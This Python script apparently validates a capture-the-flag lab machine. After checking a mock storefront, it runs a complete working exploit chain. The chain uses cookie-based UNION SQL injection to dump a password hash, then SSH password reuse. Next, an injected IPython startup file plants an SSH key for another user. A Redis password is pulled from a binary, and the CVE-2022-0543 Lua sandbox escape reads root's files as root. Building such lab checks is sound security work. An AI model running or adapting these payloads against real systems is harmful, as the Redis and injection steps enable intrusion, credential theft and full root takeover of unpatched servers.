#!/usr/bin/env python3
import base64
import http.cookiejar
import json
import os
import pathlib
import ssl
import subprocess
import time
import urllib.parse
import urllib.request

MAIN = os.environ.get("MAIN_HOST", "shared.trytopwn.test")
CHECKOUT = os.environ.get("CHECKOUT_HOST", "checkout.shared.trytopwn.test")
WEB_PROBE = os.environ["EXPECTED_WEB_PROBE"]
USER_PROBE = os.environ["EXPECTED_USER_PROBE"]
ROOT_PROBE = os.environ["EXPECTED_ROOT_PROBE"]
REDIS_PASSWORD = os.environ["REDIS_PASSWORD"]
JAMES_PASSWORD = os.environ.get("JAMES_PASSWORD", "Soleil101")
JAMES_HASH = os.environ.get("JAMES_HASH", "fc895d4eddc2fc12f995e18c865cf273")
TLS = ssl._create_unverified_context()
JAR = http.cookiejar.CookieJar()
HTTP = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(JAR),
    urllib.request.HTTPSHandler(context=TLS),
)

def request(url, data=None, headers=None):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, headers=headers or {})
    with HTTP.open(req, timeout=20) as response:
        return response.read().decode("utf-8", "replace")

def command(args, check=True, timeout=15, env=None):
    result = subprocess.run(args, text=True, capture_output=True, timeout=timeout, env=env)
    if check and result.returncode != 0:
        raise RuntimeError(
            "command failed: " + " ".join(args) +
            "\nstdout=" + result.stdout[-1200:] +
            "\nstderr=" + result.stderr[-1200:]
        )
    return result

def ssh_options():
    return [
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "ConnectTimeout=5",
        "-o", "LogLevel=ERROR",
    ]

def james_ssh(remote, check=True):
    return command([
        "sshpass", "-p", JAMES_PASSWORD, "ssh", *ssh_options(),
        "james_mason@" + MAIN, remote
    ], check=check)

def dan_ssh(key_path, remote, check=True, timeout=12):
    return command([
        "ssh", *ssh_options(),
        "-o", "BatchMode=yes",
        "-o", "PreferredAuthentications=publickey",
        "-o", "PasswordAuthentication=no",
        "-i", str(key_path),
        "dan_smith@" + MAIN, remote
    ], check=check, timeout=timeout)

def raw_cookie_request(cookie_key):
    value = urllib.parse.quote(
        json.dumps({cookie_key: "1"}, separators=(",", ":")),
        safe=""
    )
    req = urllib.request.Request(
        "https://" + CHECKOUT + "/",
        headers={"Cookie": "custom_cart=" + value}
    )
    with urllib.request.urlopen(req, context=TLS, timeout=20) as response:
        return response.read().decode("utf-8", "replace")

def main():
    print("[1/4] Normal storefront and checkout business", flush=True)
    home = request("https://" + MAIN + "/")
    assert "Shared Market" in home and "本周精选" in home
    category = request("https://" + MAIN + "/index.php?controller=category&id_category=1")
    assert "无线机械键盘" in category
    search = request("https://" + MAIN + "/index.php?controller=category&q=53GG2EF8")
    assert "无线机械键盘" in search
    product = request("https://" + MAIN + "/index.php?controller=product&id_product=1")
    assert "53GG2EF8" in product
    request(
        "https://" + MAIN + "/index.php?controller=cart&action=add",
        {"id_product": "1", "quantity": "2"}
    )
    cart = request("https://" + MAIN + "/index.php?controller=cart")
    assert "无线机械键盘" in cart and 'value="2"' in cart
    request(
        "https://" + MAIN + "/index.php?controller=cart&action=update",
        {"quantity[1]": "3"}
    )
    cart = request("https://" + MAIN + "/index.php?controller=cart")
    assert 'value="3"' in cart
    checkout = request("https://" + CHECKOUT + "/")
    assert "53GG2EF8" in checkout and "$71.70" in checkout
    confirmation = request(
        "https://" + CHECKOUT + "/",
        {
            "customer_name": "Shared Feasibility",
            "email": "shared-probe@example.test",
            "card_number": "4111111111111111",
            "expiry": "12/30",
            "cvv": "123",
        }
    )
    assert "订单已提交" in confirmation
    help_page = request("https://" + MAIN + "/index.php?controller=help")
    about_page = request("https://" + MAIN + "/index.php?controller=about")
    contact = request(
        "https://" + MAIN + "/index.php?controller=contact",
        {"name": "Test Visitor", "email": "visitor@example.test", "message": "Business flow acceptance"}
    )
    assert "帮助中心" in help_page and "关于我们" in about_page and "留言已提交" in contact
    print("PASS: home, category, search, product, cart add/update, checkout payment, Help/About/Contact", flush=True)

    print("[2/4] Three-column checkout Cookie SQL injection", flush=True)
    web_payload = "' UNION SELECT 1,(SELECT flag FROM challenge_flag WHERE name='web'),3-- -"
    web_result = raw_cookie_request(web_payload)
    assert WEB_PROBE in web_result, "Web probe marker was not returned by the second UNION column"

    user_payload = "' UNION SELECT 1,(SELECT CONCAT(username,':',password) FROM user WHERE id=1),3-- -"
    user_result = raw_cookie_request(user_payload)
    assert "james_mason" in user_result and JAMES_HASH in user_result
    james = james_ssh("id -un")
    assert james.stdout.strip() == "james_mason"
    print("PASS: second UNION column returned Web probe and original user/hash row; SSH password reuse works", flush=True)

    print("[3/4] IPython 8.0.0 cross-user startup execution", flush=True)
    key_path = pathlib.Path("/tmp/shared-probe-key")
    command(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(key_path)])
    public_key = pathlib.Path(str(key_path) + ".pub").read_text().strip()
    startup_code = (
        "import os\n"
        "os.makedirs('/home/dan_smith/.ssh', mode=0o700, exist_ok=True)\n"
        "os.chmod('/home/dan_smith/.ssh', 0o700)\n"
        "with open('/home/dan_smith/.ssh/authorized_keys', 'a') as handle:\n"
        f"    handle.write({public_key!r} + '\\n')\n"
        "os.chmod('/home/dan_smith/.ssh/authorized_keys', 0o600)\n"
    )
    encoded = base64.b64encode(startup_code.encode()).decode()
    remote = (
        "mkdir -p /opt/scripts_review/profile_default/startup && "
        "chmod -R 777 /opt/scripts_review/profile_default && "
        "printf '%s' '" + encoded + "' | base64 -d > "
        "/opt/scripts_review/profile_default/startup/ttp.py && "
        "chmod 666 /opt/scripts_review/profile_default/startup/ttp.py"
    )

    dan_login = None
    for injection_attempt in range(3):
        # Leave the previous minute's five-second cleanup window first.
        second = int(time.time()) % 60
        if second < 7:
            time.sleep(7 - second)
        elif second > 48:
            time.sleep(60 - second + 7)

        print(f"IPython startup injection attempt {injection_attempt + 1}/3", flush=True)
        james_ssh(remote)

        # The root cleanup runs five seconds after the scheduled IPython launch.
        # Retry on the next minute if this attempt misses that short window.
        deadline = time.time() + 52
        while time.time() < deadline:
            result = dan_ssh(key_path, "id -un", check=False, timeout=6)
            if result.returncode == 0 and result.stdout.strip() == "dan_smith":
                dan_login = result.stdout.strip()
                break
            time.sleep(0.75)
        if dan_login == "dan_smith":
            break

        for _ in range(8):
            cleanup_check = james_ssh(
                "test ! -e /opt/scripts_review/profile_default/startup/ttp.py",
                check=False
            )
            if cleanup_check.returncode == 0:
                break
            time.sleep(1)

    if dan_login != "dan_smith":
        raise RuntimeError("IPython startup file did not execute as dan_smith after three scheduled attempts")

    user_flag = dan_ssh(key_path, "cat /home/dan_smith/user.txt").stdout.strip()
    assert user_flag == USER_PROBE

    cleanup_removed = False
    for _ in range(65):
        cleanup_check = james_ssh(
            "test ! -e /opt/scripts_review/profile_default/startup/ttp.py",
            check=False
        )
        if cleanup_check.returncode == 0:
            cleanup_removed = True
            break
        time.sleep(1)
    assert cleanup_removed, "Root cleanup did not remove the IPython startup file"
    print("PASS: root cron cleanup removed the IPython startup file", flush=True)

    helper_output = dan_ssh(key_path, "/usr/local/bin/redis_connector_dev").stdout
    assert "redis_version:6.0.15" in helper_output

    binary = subprocess.check_output([
        "ssh", *ssh_options(), "-i", str(key_path),
        "dan_smith@" + MAIN, "cat /usr/local/bin/redis_connector_dev"
    ])
    binary_path = pathlib.Path("/tmp/redis_connector_dev")
    binary_path.write_bytes(binary)
    binary_strings = command(["strings", str(binary_path)]).stdout
    assert REDIS_PASSWORD in binary_strings, "Redis credential was not recoverable from the Go helper binary"
    print("PASS: scheduled IPython startup crossed james_mason -> dan_smith; User probe and Go helper verified", flush=True)

    print("[4/4] SSH tunnel and Debian Redis CVE-2022-0543", flush=True)
    tunnel = subprocess.Popen([
        "ssh", *ssh_options(), "-i", str(key_path), "-N",
        "-L", "16379:127.0.0.1:6379", "dan_smith@" + MAIN
    ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        redis_env = dict(os.environ, REDISCLI_AUTH=REDIS_PASSWORD)
        ready = False
        for _ in range(30):
            result = command(
                ["redis-cli", "-h", "127.0.0.1", "-p", "16379", "ping"],
                check=False, timeout=4, env=redis_env
            )
            if result.returncode == 0 and result.stdout.strip() == "PONG":
                ready = True
                break
            time.sleep(1)
        assert ready, "SSH local forwarding to loopback Redis did not become ready"

        # Verify the original machine's primary luaopen_os + os.execute path.
        os_uid_script = (
            'local os_l = package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0", "luaopen_os"); '
            'local os = os_l(); os.execute("id -u > /dev/shm/shared-os-uid"); return 0'
        )
        command([
            "redis-cli", "--raw", "-h", "127.0.0.1", "-p", "16379",
            "EVAL", os_uid_script, "0"
        ], env=redis_env)
        os_uid = dan_ssh(key_path, "cat /dev/shm/shared-os-uid").stdout.strip()
        assert os_uid == "0", "luaopen_os/os.execute did not execute as root"

        os_flag_script = (
            'local os_l = package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0", "luaopen_os"); '
            'local os = os_l(); os.execute("cat /root/root.txt > /dev/shm/shared-root-flag"); return 0'
        )
        command([
            "redis-cli", "--raw", "-h", "127.0.0.1", "-p", "16379",
            "EVAL", os_flag_script, "0"
        ], env=redis_env)
        os_root_flag = dan_ssh(key_path, "cat /dev/shm/shared-root-flag").stdout.strip()
        assert os_root_flag == ROOT_PROBE, "luaopen_os/os.execute did not retrieve the Root probe"

        uid_script = (
            'local io_l = package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0", "luaopen_io"); '
            'local io = io_l(); local f = io.popen("id -u", "r"); '
            'local result = f:read("*a"); f:close(); return result'
        )
        uid = command([
            "redis-cli", "--raw", "-h", "127.0.0.1", "-p", "16379",
            "EVAL", uid_script, "0"
        ], env=redis_env).stdout.strip()
        assert uid == "0", "CVE-2022-0543 did not execute as root; uid=" + repr(uid)

        root_script = (
            'local io_l = package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0", "luaopen_io"); '
            'local io = io_l(); local f = io.popen("cat /root/root.txt", "r"); '
            'local result = f:read("*a"); f:close(); return result'
        )
        root_flag = command([
            "redis-cli", "--raw", "-h", "127.0.0.1", "-p", "16379",
            "EVAL", root_script, "0"
        ], env=redis_env).stdout.strip()
        assert root_flag == ROOT_PROBE, "Root probe marker was not readable through Redis Lua sandbox escape"
    finally:
        tunnel.terminate()
        try:
            tunnel.wait(timeout=5)
        except subprocess.TimeoutExpired:
            tunnel.kill()

    print("PASS: Redis 6.0.15 loopback-only; luaopen_os/os.execute and luaopen_io/io.popen both execute as root", flush=True)
    print("SHARED FEASIBILITY: ALL FOUR ACCEPTANCE GROUPS PASSED", flush=True)

if __name__ == "__main__":
    main()
